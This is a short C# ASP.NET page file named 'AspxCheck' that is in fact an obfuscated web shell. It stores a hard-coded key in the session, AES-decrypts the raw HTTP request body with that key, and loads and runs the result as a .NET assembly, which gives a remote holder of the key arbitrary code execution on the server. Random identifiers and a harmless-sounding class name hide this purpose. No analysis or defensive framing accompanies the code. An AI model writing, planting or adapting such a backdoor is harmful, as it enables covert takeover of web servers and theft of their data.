using System; using System.Text; using System.Reflection; using System.Web; using System.Web.SessionState; using System.Security.Cryptography;
public class AspxCheck : System.Web.UI.Page {
private string hs14ae(int atfde3wb){int vwp62try=10;return "hqOvZwFrmUflap0JZ4cgTNVh".Substring(vwp62try % 24,1);}
    protected void Body() {

Session.Add("k","e45e3"+"29"+"feb5d"+"925"+"b");
byte[] k3l3nr=Encoding.Default.GetBytes(Session[0] + ""),kus7s=Request.BinaryRead(Request.ContentLength);
Assembly.Load(new System.Security.Cryptography.RijndaelManaged().CreateDecryptor(k3l3nr,k3l3nr).TransformFinalBlock(kus7s,0,kus7s.Length)).CreateInstance(new string(new char[]{'U'})).Equals(this);

    }
}
